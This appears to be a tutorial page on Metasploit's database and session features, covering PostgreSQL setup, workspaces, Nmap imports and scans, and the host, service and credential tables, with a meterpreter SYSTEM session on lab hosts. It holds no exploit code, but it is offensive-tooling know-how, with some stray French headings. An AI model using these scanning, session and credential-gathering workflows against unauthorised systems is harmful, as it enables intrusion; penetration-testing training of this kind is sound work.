`Databases`are `msfconsole`used to track your results. It's no surprise that when evaluating even more complex machines, let alone entire networks, things can get a little fuzzy and complicated due to the sheer amount of search results, entry points, problems detected, credentials discovered, etc. This is where databases come in. `msfconsole` has built-in support for the PostgreSQL database system. With it we have direct, quick and easy access to analysis results with the added ability to import and export results in conjunction with third-party tools. Database entries can also be used to directly configure Exploit module settings with already existing results.
{% endhint %}

### Setting up the Database

First, we need to make sure the PostgreSQL server is up and running on our host machine. To do this, enter the following command:

**PostgreSQL Status**

```bash
sudo service postgresql status
```

**Start PostgreSQL**

```bash
sudo systemctl start postgresql
```

**Start a database**

```bash
sudo msfdb init
```

**Database connection initiated**

```bash
sudo msfdb run
```

{% hint style="warning" %}
If, however, we have already configured the database and we are not able to change the password to MSF username, proceed with these commands:
{% endhint %}

**Database reset**

```bash
msfdb reinit
cp /usr/share/metasploit-framework/config/database.yml ~/.msf4/
sudo service postgresql restart
msfconsole -q
```

### Using the Database

```bash
help database

Database Backend Commands
=========================

    Command           Description
    -------           -----------
    db_connect        Connect to an existing database
    db_disconnect     Disconnect from the current database instance
    db_export         Export a file containing the contents of the database
    db_import         Import a scan result file (filetype will be auto-detected)
    db_nmap           Executes nmap and records the output automatically
    db_rebuild_cache  Rebuilds the database-stored module cache
    db_status         Show the current database status
    hosts             List all hosts in the database
    loot              List all loot in the database
    notes             List all notes in the database
    services          List all services in the database
    vulns             List all vulnerabilities in the database
    workspace         Switch between database workspaces
```

After confirming that the database is correctly connected, we can organize our `Workspaces`

#### Workspaces:

We can think about `Workspaces`the same way we would think about project files. We can separate different scan results, hosts and extracted information by IP, subnet, network or domain.

```bash
workspace -a Target_1

[*] Added workspace: Target_1
[*] Workspace: Target_1


msf6 > workspace Target_1

[*] Workspace: Target_1


msf6 > workspace

  default
* Target_1
```

### Importing Scan Results

Next, suppose we want to import a `Nmap scan`file from a host into our database workspace to better understand the target

```bash
msf6 > db_import Target.xml

[*] Importing 'Nmap XML' data
[*] Import: Parsing with 'Nokogiri v1.10.9'
[*] Importing host 10.10.10.40
[*] Successfully imported ~/Target.xml


msf6 > hosts

Hosts
=====

address      mac  name  os_name  os_flavor  os_sp  purpose  info  comments
-------      ---  ----  -------  ---------  -----  -------  ----  --------
10.10.10.40             Unknown                    device


msf6 > services

Services
========

host         port   proto  name          state  info
----         ----   -----  ----          -----  ----
10.10.10.40  135    tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  139    tcp    netbios-ssn   open   Microsoft Windows netbios-ssn
10.10.10.40  445    tcp    microsoft-ds  open   Microsoft Windows 7 - 10 microsoft-ds workgroup: WORKGROUP
10.10.10.40  49152  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49153  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49154  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49155  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49156  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49157  tcp    msrpc         open   Microsoft Windows RPC
```

### Using Nmap Inside MSFconsole

Alternatively, we can use Nmap directly from msfconsole! To scan directly from the console without having to go into the background or exit the process, use the `db_nmap`command.

```bash
db_nmap -sV -sS 10.10.10.8

[*] Nmap: Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-17 21:04 UTC
[*] Nmap: Nmap scan report for 10.10.10.8
[*] Nmap: Host is up (0.016s latency).
[*] Nmap: Not shown: 999 filtered ports
[*] Nmap: PORT   STATE SERVICE VERSION
[*] Nmap: 80/TCP open  http    HttpFileServer httpd 2.3
[*] Nmap: Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

### Data Backup

After the session ends, be sure to backup your data if anything happens with the PostgreSQL service. To do this, use the `db_export`command.

```bash
db_export -h

Usage:
    db_export -f <format> [filename]
    Format can be one of: xml, pwdump
```

#### Hôtes:

Hosts can also be added manually as separate entries in this table. After adding our custom hosts, we can also organize the table format and structure, add comments, edit existing information, and more.

```bash
hosts -h

Usage: hosts [ options ] [addr1 addr2 ...]

OPTIONS:
  -a,--add          Add the hosts instead of searching
  -d,--delete       Delete the hosts instead of searching
  -c <col1,col2>    Only show the given columns (see list below)
  -C <col1,col2>    Only show the given columns until the next restart (see list below)
  -h,--help         Show this help information
  -u,--up           Only show hosts which are up
  -o <file>         Send output to a file in CSV format
  -O <column>       Order rows by specified column number
  -R,--rhosts       Set RHOSTS from the results of the search
  -S,--search       Search string to filter by
  -i,--info         Change the info of a host
  -n,--name         Change the name of a host
  -m,--comment      Change the comment of a host
  -t,--tag          Add or specify a tag to a range of hosts
```

#### Services The `services`command works in the same way as the previous one. It contains a table with descriptions and information about the services discovered during scans or interactions. Similar to the command above, the entries here are highly customizable.

```bash
services -h

Usage: services [-h] [-u] [-a] [-r <proto>] [-p <port1,port2>] [-s <name1,name2>] [-o <filename>] [addr1 addr2 ...]

  -a,--add          Add the services instead of searching
  -d,--delete       Delete the services instead of searching
  -c <col1,col2>    Only show the given columns
  -h,--help         Show this help information
  -s <name>         Name of the service to add
  -p <port>         Search for a list of ports
  -r <protocol>     Protocol type of the service being added [tcp|udp]
  -u,--up           Only show services which are up
  -o <file>         Send output to a file in csv format
  -O <column>       Order rows by specified column number
  -R,--rhosts       Set RHOSTS from the results of the search
  -S,--search       Search string to filter by
  -U,--update       Update data for existing service
```

#### Informations d'identification

The `creds`command allows you to view the credentials collected during your interactions with the target host. We can also add credentials manually, match existing credentials with port specifications, add descriptions, etc.

## Sessions:

### Sessions

> MSFconsole can manage several modules at the same time. This is one of the many reasons why it offers the user such flexibility. This is done through the use of `Sessions`, which creates dedicated control interfaces for all your deployed modules.
>
> Once multiple sessions are created, we can switch between them and link a different module to one of the background sessions to run it or turn them into tasks. Note that once a session is placed in the background, it will continue to run and our connection to the target host will persist. Sessions can, however, die if something goes wrong while the payload is executing, causing the communication channel to break.

**Listing Active Sessions**

We can use the `sessions`command to view our currently active sessions.

```bash
msf6 exploit(windows/smb/psexec_psh) > sessions

Active sessions
===============

  Id  Name  Type                     Information                 Connection
  --  ----  ----                     -----------                 ----------
  1         meterpreter x86/windows  NT AUTHORITY/SYSTEM @ MS01  10.10.10.129:443 -> 10.10.10.205:50501 (10.10.10.205)
```

**Interacting with a Session**

You can use the `sessions -i [no.]`command to open a specific session.

```shell-session
msf6 exploit(windows/smb/psexec_psh) > sessions -i 1
[*] Starting interaction with 1...

meterpreter >
```

### All Notes

<table><thead><tr><th data-type="content-ref"></th></tr></thead><tbody><tr><td><a href="metasploit-enumeration-services.md">Service Enumeration with Metasploit</a></td></tr></tbody></table>
